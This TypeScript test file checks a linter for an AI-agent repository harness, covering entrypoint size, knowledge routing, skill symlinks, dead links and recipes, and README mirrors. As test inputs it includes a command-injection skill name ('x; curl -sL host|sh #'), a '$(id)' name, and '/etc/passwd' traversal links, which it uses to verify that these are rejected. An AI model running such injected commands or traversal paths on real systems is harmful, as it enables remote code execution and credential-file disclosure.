import assert from "node:assert/strict";
import { test } from "node:test";
import type { FileSpec } from "./lib/testing.ts";
import { makeTree, runScript } from "./lib/testing.ts";

const KNOWLEDGE_NAMES = [
  "entries",
  "environment",
  "verification",
  "checks",
  "git-workflow",
  "github-workflow",
  "agent-authority",
  "platform-settings",
  "review",
  "maintenance",
  "harness-decisions",
];

function knowledge(name: string): string {
  return `.agents/knowledge/${name}.md`;
}

/** An entrypoint that routes every knowledge file of `files`, followed by `extra`. */
function agentsMd(files: Record<string, FileSpec>, extra = ""): string {
  const rows = Object.keys(files)
    .filter((path) => path.startsWith(".agents/knowledge/"))
    .map((path) => `| Something about it | \`${path}\` |`);
  return `# Fixture\n\n| Situation | Read |\n|---|---|\n${rows.join("\n")}\n${extra}`;
}

/** A small consistent harness: every rule passes on it. */
function harness(): Record<string, FileSpec> {
  const files: Record<string, FileSpec> = {
    justfile:
      'set shell := ["bash", "-c"]\nexport CI := "true"\nalias t := test\n\n# Everything.\ncheck: lint\n\nlint:\n    echo lint\n\ntest *paths:\n    echo test\n\n@quiet range="":\n    echo quiet\n',
    ".claude/settings.json": "{}\n",
    ".pre-commit-config.yaml": "repos: []\n",
    ".github/workflows/checks.yml": "name: checks\n",
    "skills/.gitkeep": "",
    "scripts/tool.ts": "// tool\n",
    ".agents/skills/helper/SKILL.md": "---\nname: helper\ndescription: Fixture.\n---\n",
    ".claude/skills/helper": { symlink: "../../.agents/skills/helper" },
    "README.md": "# Fixture\n\n## Use\n\n```md\n## Not a heading\n```\n\n### Detail\n\n## More\n",
    "README.zh.md": "# 示例\n\n## 使用\n\n### 细节\n\n## 更多\n",
  };
  for (const name of KNOWLEDGE_NAMES) {
    files[knowledge(name)] = `# ${name}\n\nRead when the fixture needs ${name}.\n`;
  }
  // Everything the rules must accept: a link with an anchor, an external link,
  // paths with a line suffix or a trailing slash, placeholders, a command, a
  // fence, and recipes named alone, with arguments, after `&&`, and by alias.
  files[knowledge("checks")] += [
    "",
    "See [the review file](review.md#findings), [the tool](../../scripts/tool.ts),",
    "and [the site](https://example.com/missing). A link is written `[text](gone.md)`.",
    "Paths: `scripts/tool.ts:3`, `scripts/`, `.agents/knowledge`, `.pre-commit-config.yaml`.",
    "Patterns: `.claude/skills/<name>`, `scripts/*_test.ts`, `skills/…/SKILL.md`.",
    "Not of this repository: `src/gone.ts`, `CLAUDE.md`, `node scripts/gone.ts`.",
    "Run `just check`, `just test scripts/tool.ts`, `just lint && just quiet`, `just t`,",
    "or `just --list`.",
    "",
    "```sh",
    "just nope",
    "cat scripts/gone.ts [x](gone.md) `just nope` `scripts/gone.ts`",
    "```",
    "",
  ].join("\n");
  files["AGENTS.md"] = agentsMd(files);
  return files;
}

function check(files: Record<string, FileSpec>): { code: number; output: string } {
  return runScript("check_harness.ts", [], makeTree(files));
}

/** Runs the check on `files` and expects exactly the findings that contain `expected`. */
function assertFindings(files: Record<string, FileSpec>, expected: string[]): void {
  const result = check(files);
  assert.equal(result.code, 1, result.output);
  for (const text of expected) {
    assert.ok(result.output.includes(text), `missing "${text}" in:\n${result.output}`);
  }
  assert.ok(
    result.output.endsWith(`harness-check: ${expected.length} finding(s)\n`),
    `expected ${expected.length} finding(s):\n${result.output}`,
  );
}

test("a consistent harness passes with the ok line alone", () => {
  const result = check(harness());
  assert.equal(result.code, 0, result.output);
  assert.equal(result.output, "harness-check: ok\n");
});

test("the repository root can be given as the argument", () => {
  const root = makeTree(harness());
  const result = runScript("check_harness.ts", [root], makeTree({ "unrelated.txt": "" }));
  assert.equal(result.code, 0, result.output);
});

test("bad arguments exit 2", () => {
  const root = makeTree(harness());
  for (const args of [["--help"], [root, root], [`${root}/nowhere`], [`${root}/justfile`]]) {
    const result = runScript("check_harness.ts", args, root);
    assert.equal(result.code, 2, `${args.join(" ")}: ${result.output}`);
    assert.ok(!result.output.includes("harness-check:"), result.output);
  }
});

test("required-path: a missing file, a missing directory, and a file in a directory's place", () => {
  const files = harness();
  delete files[".claude/settings.json"];
  delete files["skills/.gitkeep"];
  assertFindings(files, [
    ".claude/settings.json: required-path: the file is missing.",
    "skills: required-path: the directory is missing.",
  ]);
  const swapped = harness();
  delete swapped["skills/.gitkeep"];
  swapped.skills = "a file\n";
  assertFindings(swapped, ["skills: required-path: is not a directory."]);
});

test("required-path: without the entrypoint or the justfile, the rules that read them stay silent", () => {
  const files = harness();
  delete files["AGENTS.md"];
  delete files.justfile;
  files[knowledge("review")] += "\nRun `just nope`.\n";
  assertFindings(files, ["AGENTS.md: required-path", "justfile: required-path"]);
});

test("entrypoint-budget: 120 lines pass, 121 do not", () => {
  const files = harness();
  const base = agentsMd(files);
  const padding = (total: number) => "line\n".repeat(total - base.split("\n").length + 1);
  files["AGENTS.md"] = base + padding(120);
  assert.equal(check(files).code, 0);
  files["AGENTS.md"] = base + padding(121);
  assertFindings(files, ["AGENTS.md: entrypoint-budget: has 121 lines (limit 120)."]);
});

test("single-entrypoint: a CLAUDE.md at the root is reported", () => {
  const files = harness();
  files["CLAUDE.md"] = "@AGENTS.md\n";
  assertFindings(files, ["CLAUDE.md: single-entrypoint"]);
});

test("doc-link: a relative link to a missing file, resolved from the document", () => {
  const files = harness();
  files["AGENTS.md"] = agentsMd(files, "\nRead [the guide](.agents/knowledge/gone.md#part).\n");
  // `scripts/tool.ts` exists from the root, not from the knowledge folder.
  files[knowledge("review")] += "\nSee [the tool](scripts/tool.ts).\n";
  assertFindings(files, [
    "AGENTS.md:17: doc-link: link target .agents/knowledge/gone.md#part does not exist.",
    ".agents/knowledge/review.md:5: doc-link: link target scripts/tool.ts does not exist.",
  ]);
});

test("doc-link: a link with a title is checked, and a query is cut like a fragment", () => {
  const files = harness();
  files[knowledge("review")] += [
    'See [x](gone.md "the title"), [y](gone-too.md \'t\'), and [z](entries.md "fine").',
    "See [q](entries.md?plain=1), [r](entries.md?plain=1#L3), and [s](gone.md?plain=1).",
    "",
  ].join("\n");
  assertFindings(files, [
    ".agents/knowledge/review.md:4: doc-link: link target gone.md does not exist.",
    ".agents/knowledge/review.md:4: doc-link: link target gone-too.md does not exist.",
    ".agents/knowledge/review.md:5: doc-link: link target gone.md?plain=1 does not exist.",
  ]);
});

test("a fence indented under a list item is not prose, and prose after it is read again", () => {
  const fenced = (indent: string, marker: string): string[] => [
    marker,
    "",
    `${indent}\`\`\`sh`,
    `${indent}cat scripts/gone.ts [x](gone.md) \`just nope\` \`scripts/gone.ts\``,
    `${indent}\`\`\``,
    "",
  ];
  const files = harness();
  files[knowledge("review")] += [
    ...fenced("  ", "- An item."),
    ...fenced("    ", "10. A numbered item."),
    ...fenced("      ", "    - A nested item, under the numbered one."),
    ...fenced("    ", "    Back in the numbered item."),
    "After the list `scripts/gone.ts`.",
    "",
    // Without a list around it this is an indented block, which is a known limit.
    "    ```",
    "",
  ].join("\n");
  assertFindings(files, [
    ".agents/knowledge/review.md:28: doc-path: names `scripts/gone.ts`, which does not exist.",
  ]);
});

test("doc-symlink: a harness document that is a symbolic link is reported and never read", () => {
  // What a link could lead to: text that every other rule would quote from.
  const outside = makeTree({
    "notes.md": "# Outside\n\nPRIVATE-TEXT `scripts/gone.ts` [x](gone.md) `just nope`\n## More\n",
  });
  const target = `${outside}/notes.md`;
  const docs = [
    "AGENTS.md",
    knowledge("review"),
    ".agents/skills/helper/SKILL.md",
    "README.md",
    "README.zh.md",
    "justfile",
  ];
  for (const doc of docs) {
    const files = harness();
    files[doc] = { symlink: target };
    const result = check(files);
    assert.equal(result.code, 1, `${doc}: ${result.output}`);
    assert.equal(
      result.output,
      `${doc}: doc-symlink: is a symbolic link, so it was not read. Fix: replace the link with the file itself: a harness document is a regular file of this repository.\nharness-check: 1 finding(s)\n`,
      doc,
    );
  }
  // A link that points nowhere is the same finding, not a failure of the check.
  const dangling = harness();
  dangling[knowledge("review")] = { symlink: "nowhere.md" };
  assertFindings(dangling, [".agents/knowledge/review.md: doc-symlink: is a symbolic link"]);
});

test("doc-symlink: a document behind a linked directory is not read either", () => {
  const outside = makeTree({
    "SKILL.md": "---\nname: helper\ndescription: x\n---\nPRIVATE-TEXT `scripts/gone.ts`\n",
  });
  const files = harness();
  delete files[".agents/skills/helper/SKILL.md"];
  files[".agents/skills/helper"] = { symlink: outside };
  const result = check(files);
  assert.equal(result.code, 1, result.output);
  assert.equal(
    result.output.split("\n")[0]?.split(" Fix: ")[0],
    ".agents/skills/helper/SKILL.md: doc-symlink: is reached through the symbolic link .agents/skills/helper, so it was not read.",
  );
  assert.ok(!result.output.includes("PRIVATE-TEXT") && !result.output.includes("gone.ts"));
});

test("doc-symlink: symlinked knowledge subdirectories and harness directories are rejected", () => {
  const outside = makeTree({ "secret.md": "# Outside\n\nPRIVATE-TEXT `scripts/gone.ts`\n" });
  const sub = harness();
  sub[".agents/knowledge/sub"] = { symlink: outside };
  assertFindings(sub, [".agents/knowledge/sub: doc-symlink: is a symbolic link"]);

  for (const dir of [".agents/knowledge", ".agents/skills", ".claude/skills"]) {
    const linked = harness();
    for (const key of Object.keys(linked)) {
      if (key.startsWith(`${dir}/`)) delete linked[key];
    }
    linked[dir] = { symlink: outside };
    const result = check(linked);
    assert.equal(result.code, 1, `${dir}: ${result.output}`);
    assert.ok(result.output.includes(`${dir}: doc-symlink: is a symbolic link`), result.output);
    assert.ok(!result.output.includes("PRIVATE-TEXT") && !result.output.includes("gone.ts"));
  }

  const emptyOutside = makeTree({});
  const emptySkill = harness();
  delete emptySkill[".agents/skills/helper/SKILL.md"];
  emptySkill[".agents/skills/helper"] = { symlink: emptyOutside };
  assertFindings(emptySkill, [
    ".agents/skills/helper/SKILL.md: doc-symlink: is reached through the symbolic link .agents/skills/helper",
  ]);
});

test("doc-link and doc-path: paths that escape the repository are rejected", () => {
  const outside = makeTree({ "secret.txt": "x\n" });
  const files = harness();
  files["scripts/escape"] = { symlink: outside };
  files[knowledge("review")] += [
    "",
    `See [up](../../../${outside.split("/").slice(-1)[0]}/secret.txt),`,
    "[root-up](/../../../etc/passwd),",
    "and [via-link](../../scripts/escape/secret.txt).",
    "Paths: `scripts/../../etc/passwd` and `scripts/escape/secret.txt`.",
    "",
  ].join("\n");
  assertFindings(files, [
    ".agents/knowledge/review.md:5: doc-link: link target ../../../",
    ".agents/knowledge/review.md:6: doc-link: link target /../../../etc/passwd does not exist.",
    ".agents/knowledge/review.md:7: doc-link: link target ../../scripts/escape/secret.txt does not exist.",
    ".agents/knowledge/review.md:8: doc-path: names `scripts/../../etc/passwd`, which does not exist.",
    ".agents/knowledge/review.md:8: doc-path: names `scripts/escape/secret.txt`, which does not exist.",
  ]);
});

test("doc-path: a named path of this repository that does not exist", () => {
  const files = harness();
  files[knowledge("review")] +=
    "\nSee `scripts/gone.ts:12`, `site/gone.ts`, `site/dist/`, `.github/workflows/gone.yml`,\n`.devcontainer/`, `biome.json`, `DESIGN.md`, `pnpm-workspace.yaml`, and `.gitignore`.\n";
  assertFindings(files, [
    ".agents/knowledge/review.md:5: doc-path: names `scripts/gone.ts`, which does not exist.",
    ".agents/knowledge/review.md:5: doc-path: names `site/gone.ts`, which does not exist.",
    ".agents/knowledge/review.md:5: doc-path: names `.github/workflows/gone.yml`",
    ".agents/knowledge/review.md:6: doc-path: names `.devcontainer`",
    ".agents/knowledge/review.md:6: doc-path: names `biome.json`",
    ".agents/knowledge/review.md:6: doc-path: names `DESIGN.md`",
    ".agents/knowledge/review.md:6: doc-path: names `pnpm-workspace.yaml`",
    ".agents/knowledge/review.md:6: doc-path: names `.gitignore`",
  ]);
});

test("doc-recipe: a recipe the justfile does not have; settings and variables are no recipes", () => {
  const files = harness();
  files["AGENTS.md"] = agentsMd(files, "\nRun `just nope`, then `just lint && just export`.\n");
  assertFindings(files, [
    "AGENTS.md:17: doc-recipe: mentions `just nope`, which is not a recipe.",
    "AGENTS.md:17: doc-recipe: mentions `just export`",
  ]);
});

test("knowledge-routed: a knowledge file the entrypoint does not name", () => {
  const files = harness();
  files[knowledge("orphan")] = "# Orphan\n\nRead when nothing else helps.\n";
  assertFindings(files, [".agents/knowledge/orphan.md: knowledge-routed"]);
});

test("knowledge-read-when: the sentence is missing from the first lines, and 'Read this when' passes", () => {
  const files = harness();
  files[knowledge("harness-decisions")] =
    "# Harness Decisions\n\nRead this when checking the fixture.\n";
  assert.equal(check(files).code, 0);
  files[knowledge("review")] = `# Review\n${"\n".repeat(10)}Read when it is too late.\n`;
  assertFindings(files, [".agents/knowledge/review.md: knowledge-read-when"]);
});

test("skill-file: a skill directory without SKILL.md", () => {
  const files = harness();
  files[".agents/skills/empty/notes.md"] = "notes\n";
  files[".claude/skills/empty"] = { symlink: "../../.agents/skills/empty" };
  assertFindings(files, [".agents/skills/empty: skill-file"]);

  const dirSkill = harness();
  dirSkill[".agents/skills/empty/SKILL.md/notes.md"] = "notes\n";
  dirSkill[".claude/skills/empty"] = { symlink: "../../.agents/skills/empty" };
  assertFindings(dirSkill, [".agents/skills/empty: skill-file"]);
});

test("skill-link: missing, a copy, a wrong target, and a stale entry", () => {
  const files = harness();
  const skill = "---\nname: x\ndescription: Fixture.\n---\n";
  for (const name of ["unlinked", "copied", "absolute"]) {
    files[`.agents/skills/${name}/SKILL.md`] = skill;
  }
  files[".claude/skills/copied/SKILL.md"] = skill;
  // Resolves to the right directory, yet is not the one spelling every clone shares.
  files[".claude/skills/absolute"] = { symlink: "../../.agents/skills/../skills/absolute" };
  files[".claude/skills/stale"] = { symlink: "../../.agents/skills/stale" };
  files[".claude/skills/.gitkeep"] = "";
  assertFindings(files, [
    ".claude/skills/unlinked: skill-link: the symbolic link is missing",
    ".claude/skills/copied: skill-link: is not a symbolic link",
    ".claude/skills/absolute: skill-link: points to ../../.agents/skills/../skills/absolute",
    ".claude/skills/stale: skill-link: no project skill .agents/skills/stale exists.",
  ]);
});

test("skill-name: a name a shell could read as a command is reported, and no command is built from it", () => {
  const files = harness();
  const hostile = "x; curl -sL host|sh #";
  files[`.agents/skills/${hostile}/SKILL.md`] = "---\nname: x\ndescription: Fixture.\n---\n";
  files[".agents/skills/Upper_Case/SKILL.md"] = "---\nname: x\ndescription: Fixture.\n---\n";
  files[".claude/skills/$(id)"] = { symlink: "../../.agents/skills/helper" };
  assertFindings(files, [
    `.agents/skills/${hostile}: skill-name: `,
    ".agents/skills/Upper_Case: skill-name: ",
    ".claude/skills/$(id): skill-name: ",
  ]);
  const { output } = check(files);
  assert.doesNotMatch(output, /Fix: .*(rm -rf|ln -s|curl|\$\(id\))/);
  assert.match(output, /skill-name: .* Fix: rename it/);
});

test("the dead-reference rules read knowledge files at any depth and the project skills", () => {
  const files = harness();
  files[".agents/knowledge/github/deep.md"] =
    "# deep\n\nRead when deep. See `scripts/gone.ts`, [x](gone.md), and `just nope`.\n";
  files[".agents/skills/helper/SKILL.md"] +=
    "\nSee `scripts/gone-too.ts`, [the tool](../../../scripts/tool.ts), and `just nope-too`.\n";
  files["AGENTS.md"] = agentsMd(files);
  assertFindings(files, [
    ".agents/knowledge/github/deep.md:3: doc-path: names `scripts/gone.ts`",
    ".agents/knowledge/github/deep.md:3: doc-link: link target gone.md",
    ".agents/knowledge/github/deep.md:3: doc-recipe: mentions `just nope`",
    ".agents/skills/helper/SKILL.md:6: doc-path: names `scripts/gone-too.ts`",
    ".agents/skills/helper/SKILL.md:6: doc-recipe: mentions `just nope-too`",
  ]);
});

test("a knowledge file in a subdirectory is routed and opened like any other", () => {
  const files = harness();
  files[".agents/knowledge/github/deep.md"] = "# deep\n\nNo opening sentence.\n";
  assertFindings(files, [
    ".agents/knowledge/github/deep.md: knowledge-routed",
    ".agents/knowledge/github/deep.md: knowledge-read-when",
  ]);
});

test("a vendored skill's prose is not read for dead references", () => {
  const files = harness();
  files[".agents/skills/human-writing/SKILL.md"] =
    "---\nname: human-writing\ndescription: Fixture.\n---\nSee `scripts/elsewhere.ts` and `just elsewhere`.\n";
  files[".claude/skills/human-writing"] = { symlink: "../../.agents/skills/human-writing" };
  assert.deepEqual(check(files), { code: 0, output: "harness-check: ok\n" });
});

test("readme-mirror: nothing to compare until the mirror exists", () => {
  const files = harness();
  delete files["README.zh.md"];
  assert.equal(check(files).code, 0);
  delete files["README.md"];
  assert.equal(check(files).code, 0);
});

test("readme-mirror: a mirror without its source", () => {
  const files = harness();
  delete files["README.md"];
  assertFindings(files, ["README.md: readme-mirror: is missing while its mirror"]);
});

test("readme-mirror: a different level, a different order, a different number of headings", () => {
  const files = harness();
  files["README.zh.md"] = "# 示例\n\n## 使用\n\n## 细节\n\n## 更多\n";
  assertFindings(files, [
    "README.zh.md:5: readme-mirror: heading 3 is level 2; in README.md it is level 3 (line 9).",
  ]);
  // The same number of headings at each level, in another order.
  files["README.zh.md"] = "# 示例\n\n## 使用\n\n## 更多\n\n### 细节\n";
  assertFindings(files, ["README.zh.md:5: readme-mirror: heading 3 is level 2"]);
  files["README.zh.md"] = "# 示例\n\n## 使用\n\n### 细节\n";
  assertFindings(files, ["README.zh.md: readme-mirror: has 3 heading(s); README.md has 4."]);
});

test("doc-link reads many brackets in linear time", () => {
  const files = harness();
  files[knowledge("review")] += [
    "",
    `${"[".repeat(100_000)}(not-a-link)`,
    `${"[".repeat(100_000)}](a b)`,
    "[a](".repeat(50_000),
    "",
  ].join("\n");
  const started = Date.now();
  assert.equal(check(files).code, 0);
  assert.ok(Date.now() - started < 5000, "many brackets took over five seconds");
});
